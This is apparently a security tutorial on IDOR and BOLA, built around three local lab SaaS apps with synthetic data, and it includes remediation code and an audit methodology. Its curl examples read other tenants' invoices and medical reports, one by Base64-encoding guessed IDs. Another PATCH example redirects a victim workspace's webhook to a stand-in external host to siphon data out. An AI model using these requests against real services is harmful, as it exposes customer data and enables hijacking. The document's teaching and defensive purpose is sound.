---
title: "Why Your SaaS App Still Fails at IDOR and BOLA (and How to Audit It Properly)"
description: "Practical breakdown of IDOR and BOLA across three SaaS architectures (Fintech, HealthTech, and AI), sibling endpoints, Base64 obfuscation, PATCH mutations, and AZN testing."
sidebar:
  label: "IDOR & BOLA in SaaS"
  order: 2
---

Many startups build their stack with mandatory HTTPS, signed JWTs, continuous deployment pipelines, and modern frameworks, yet leave open the number-one vulnerability across web applications and APIs: returning another customer's data whenever someone swaps an identifier in the request. In classic web applications this is usually called **IDOR** (*Insecure Direct Object Reference*); in the OWASP API Security Top 10 it sits at the top as **BOLA** (*Broken Object Level Authorization*, API1:2023). The label changes with the layer, but the root flaw is identical: the server knows exactly who you are, yet forgets to check whether the requested object belongs to you.

This bug rarely stems from ignorance about security. More often, it comes from shipping features fast while assuming **authentication** (verifying the session or JWT) somehow covers **object-level authorization**. Once a route accepts an `id=1043` query parameter, an encoded token, or a workspace ID inside JSON and queries the database without scoping by the authenticated tenant, login security remains intact while customer isolation collapses.

To illustrate how this behaves across real business workflows without ever touching third-party platforms, I built three isolated local lab applications with synthetic data representing common SaaS architectures: **FactuCloud** (B2B electronic invoicing), **MediPulse** (clinical lab portal using Base64-encoded references), and **KoraAI** (multi-tenant AI agent console supporting `PATCH` mutations). This note walks through all three cases, explains why automated scanners miss them, and details the manual verification and code fixes that eliminate them.

## Why automated scanners miss IDOR and BOLA

A DAST scanner or SAST rule can flag missing security headers, outdated packages, or classic injection sinks, yet routinely overlooks object-level authorization flaws. The limitation is structural: deciding whether an `HTTP 200 OK` response is legitimate or a cross-tenant data leak requires understanding business ownership between two distinct sessions.

From the outside, `/factura?id=1042` and `/factura?id=1043` return the same status code, identical HTML template or JSON schema, and zero error messages. Without two independent test accounts and an explicit ownership assertion, an automated crawler cannot tell that invoice `1042` belongs to `Grupo Korva S.A.C.` while `1043` belongs to another company.

![Figure 1: Comparison between an unscoped direct lookup and session-derived AZN tenant validation](/images/idor-bola-saas/en/fig1-idor-vs-azn-architecture.svg)

*Figure 1: Vulnerable flow versus fixed flow. A valid JWT passes the authentication middleware in both cases; isolation depends entirely on enforcing tenant ownership at the data-access and authorization layer.*

## Case 1: FactuCloud (B2B Fintech), horizontal IDOR and sibling endpoints

**FactuCloud** simulates a B2B e-invoicing portal. Ana Torres logs into her `Grupo Korva S.A.C.` account (`tenant_id: korva`) and opens her monthly invoice at `/factura?id=1042`. The top bar shows her corporate session and the page displays invoice `F001-0001042` for `S/ 4,800.00`, matching her company tax ID and legal name.

![Figure 2: Normal view in FactuCloud showing Ana Torres's session and Grupo Korva's own invoice](/images/idor-bola-saas/screens/fig2-factucloud-normal.png)

*Figure 2: Normal state in FactuCloud. Ana Torres (`Grupo Korva S.A.C.`) inspects her own invoice `F001-0001042`.*

When changing only the query parameter to `id=1043` while keeping the exact same `Grupo Korva` cookie and session context, the backend fetches the record strictly by primary key (`SELECT * FROM facturas WHERE id = 1043`) without checking the authenticated `tenant_id`. The page renders cleanly: the top navigation still shows Ana Torres, while the body exposes the tax ID, address, billing email, and `S/ 18,500.00` totals belonging to `Clínica Altamira Salud S.A.C.`.

![Figure 3: Horizontal IDOR in FactuCloud after swapping id=1042 for id=1043](/images/idor-bola-saas/screens/fig3-factucloud-idor.png)

*Figure 3: Horizontal IDOR in FactuCloud. With Grupo Korva's session still active in the header, changing `id=1043` exposes Clínica Altamira Salud's invoice.*

Real-world audits frequently reveal a second blind spot right next to the main page: **sibling endpoints**. Teams often patch the primary HTML view `/factura` while leaving tax XML downloads, PDF exports, or backing JSON API endpoints unprotected.

```bash
# Unprotected sibling XML and JSON endpoints on the local lab
curl -i "http://127.0.0.1:5080/factucloud/xml?id=1043"
curl -i "http://127.0.0.1:5080/factucloud/api/facturas/1043"

# Protected route returning HTTP 403 Forbidden before serializing data
curl -i "http://127.0.0.1:5080/factucloud/seguro/api/facturas/1043"
```

Once the server checks `factura.tenant_id == session.tenant_id` before emitting any representation or file export, cross-tenant lookups respond with `HTTP 403 Forbidden` and emit an audit event without leaking invoice details.

![Figure 4: HTTP 403 Forbidden response on FactuCloud's protected route](/images/idor-bola-saas/screens/fig4-factucloud-403.png)

*Figure 4: Proper enforcement at `/seguro/factura?id=1043`. The server validates object ownership against the active session and denies access with `HTTP 403 Forbidden`.*

## Case 2: MediPulse (HealthTech), why Base64 and UUIDs are not authorization

Product teams often attempt to hide sequential identifiers using Base64, hexadecimal strings, or predictable hashes so users will not edit numbers in the address bar. **MediPulse** models a patient lab portal where Camila Herrera (`Patient #1482`) opens her report at `/informes?ref=MTQ4Mg==`.

At first glance, `MTQ4Mg==` looks opaque. Inspecting the request or decoding the parameter immediately reveals standard Base64 for the numeric identifier `1482`. Encoding `1483` (`MTQ4Mw==`) and replaying the request under the same session opens another patient's cardiometabolic panel and national ID number.

```bash
printf '1482' | base64   # MTQ4Mg==
printf '1483' | base64   # MTQ4Mw==

curl -i "http://127.0.0.1:5080/medipulse/informes?ref=MTQ4Mw=="
curl -i "http://127.0.0.1:5080/medipulse/seguro/informes?ref=MTQ4Mw=="
```

![Figure 5: IDOR via Base64-encoded reference in MediPulse](/images/idor-bola-saas/screens/fig5-medipulse-base64-idor.png)

*Figure 5: Base64-obfuscated IDOR in MediPulse. The active session belongs to patient #1482, yet `ref=MTQ4Mw==` decodes to `1483` and returns another patient's medical report.*

It is worth clarifying the exact role of **UUIDv4**: 128-bit random identifiers provide genuine protection against blind sequential enumeration (preventing attackers from brute-forcing `1042, 1043, 1044`), yet they **do not replace server-side authorization**. UUIDs regularly leak through shared links, support tickets, list responses, notification emails, and browser caches. If the backend accepts a UUID without checking ownership, IDOR/BOLA remains exploitable as soon as a reference surfaces.

## Case 3: KoraAI (AI SaaS), write-side BOLA and cross-tenant hijacking

BOLA becomes far more severe when it moves beyond read endpoints (`GET`) into state-changing operations (`PATCH`, `PUT`, `POST`, or `DELETE`). **KoraAI** represents a multi-tenant console where organizations configure AI agents connected to internal document stores and outbound event webhooks.

In normal usage, Martín Paredes belongs to `NovaEdTech` (`org_nova`) and manages workspace `ws_108`. Sending a `PATCH` request to workspace `ws_204`, owned by a different customer (`LegalFlow S.A.C.`, `org_legalflow`), succeeds against `/api/v1/workspaces/ws_204/agent` because the server updates the record without checking whether `org_nova` owns `ws_204`.

```bash
# Cross-tenant mutation succeeding due to missing object-level authorization
curl -i -X PATCH "http://127.0.0.1:5080/koraai/api/v1/workspaces/ws_204/agent" \
  -H "Content-Type: application/json" \
  -d '{"webhook_url":"https://audit.externo.example/hook"}'

# Fixed route validating owner_org == session.org_id
curl -i -X PATCH "http://127.0.0.1:5080/koraai/seguro/api/v1/workspaces/ws_204/agent" \
  -H "Content-Type: application/json" \
  -d '{"webhook_url":"https://audit.externo.example/hook"}'
```

![Figure 6: Cross-tenant BOLA mutation in KoraAI console via PATCH](/images/idor-bola-saas/screens/fig6-koraai-bola-write.png)

*Figure 6: Write-side BOLA in KoraAI. An operator in `org_nova` overwrites the `webhook_url` and `system_prompt` of `ws_204` (`org_legalflow`), redirecting confidential contract outputs to an external endpoint.*

In production SaaS, this pattern turns an authorization oversight into silent data exfiltration and integrity compromise: the victim continues prompting their assistant normally while contract extracts flow out through the attacker's webhook.

## Manual authorization testing methodology (AZN)

Auditing access control rigorously (aligned with `WSTG-ATHZ-04` and OWASP ASVS V4/V8) requires more than checking whether a user can open their own record. Every reliable review executes **both positive and negative cross-actor tests** across distinct contexts: resource owner (`Actor A`), a lower-privileged peer within the same tenant (`Actor B`), a user in a separate tenant (`Actor C`), and unauthenticated requests.

![Figure 7: Multi-actor validation matrix for manual AZN authorization testing](/images/idor-bola-saas/en/fig7-azn-testing-matrix.svg)

*Figure 7: Minimum multi-actor authorization matrix. Access control is only verified when negative cross-checks fail explicitly with `403` or `404`.*

During manual audits, pay special attention to four surfaces where teams commonly forget to replicate primary-view checks:

| Often-missed vector | How it shows up | What to verify manually |
|---|---|---|
| **Exports and async jobs** | `/export/pdf`, `/xml`, `/jobs/{job_id}/download`, or presigned URLs | Replay downloads with `Actor C`'s cookie and also unauthenticated |
| **Identity mass assignment** | `org_id`, `tenant_id`, or `owner_id` accepted in JSON payloads | Submit a foreign `tenant_id` on `POST`/`PATCH` and confirm the backend ignores or rejects it |
| **Trusted routing headers** | `X-Tenant-Id`, `X-Organization`, or `X-User-Id` read without matching the JWT | Tamper the header while keeping a valid JWT from another org |
| **Batch endpoints and GraphQL** | Array queries (`ids: ["1042", "1043"]`) or nested object resolvers | Mix one owned ID and one foreign ID in the same request to catch partial leaks |

## Code remediation and continuous verification

Fixing IDOR and BOLA permanently means deriving tenant authority exclusively from the server-verified session and backing it with enforceable invariants.

### 1. Always derive tenant scope from the session and enforce it in queries

Loading a record by primary key first and relying on scattered `if` statements across controllers is error-prone. A cleaner pattern forces data-access helpers to accept `session_tenant_id` as a mandatory query scope.

```python
# Vulnerable: looks up object strictly by client-supplied ID
def obtener_factura(db, factura_id: str):
    return db.query("SELECT * FROM facturas WHERE id = %s", (factura_id,))

# Safe: constrains lookup to the session's authenticated tenant
def obtener_factura_segura(db, factura_id: str, session_tenant_id: str):
    factura = db.query(
        "SELECT * FROM facturas WHERE id = %s AND tenant_id = %s",
        (factura_id, session_tenant_id),
    )
    if factura is None:
        raise ForbiddenError("Resource outside authenticated tenant scope")
    return factura
```

### 2. Centralized policy, `403` vs `404`, and PostgreSQL RLS defense-in-depth

* **Single authorization policy across every output:** the exact ownership check protecting the primary view must guard `/xml`, `/pdf`, `/api/`, and background export workers.
* **Choosing `403` vs `404`:** when confirming whether an ID exists leaks sensitive context (such as patient records or numbered invoices), returning `404 Not Found` for out-of-scope objects prevents existence enumeration; in B2B admin consoles where IDs are internal workflow values, `403 Forbidden` supports clear audit logging.
* **PostgreSQL Row-Level Security (RLS):** as a second safety net against developer mistakes in future queries, binding RLS policies to `app.current_tenant_id` per connection prevents the database engine from returning cross-tenant rows.
* **Automated negative CI/CD integration tests:** every new resource endpoint should ship with at least one automated integration check where `Actor C` attempts to read and mutate an object owned by `Actor A` and asserts `403` or `404`. Without that negative test, later refactoring can silently reintroduce the bug while all functional tests remain green.

## References

* OWASP Top 10: [A01 Broken Access Control](https://owasp.org/www-project-top-ten/)
* OWASP API Security Top 10: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/)
* OWASP Web Security Testing Guide: [WSTG-ATHZ-04 Testing for Insecure Direct Object References](https://wstg.owasp.org/v4.2/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References/)
* OWASP ASVS: [Application Security Verification Standard (Access Control)](https://owasp.org/www-project-application-security-verification-standard/)
* PortSwigger Web Security Academy: [Insecure direct object references (IDOR)](https://portswigger.net/web-security/access-control/idor)
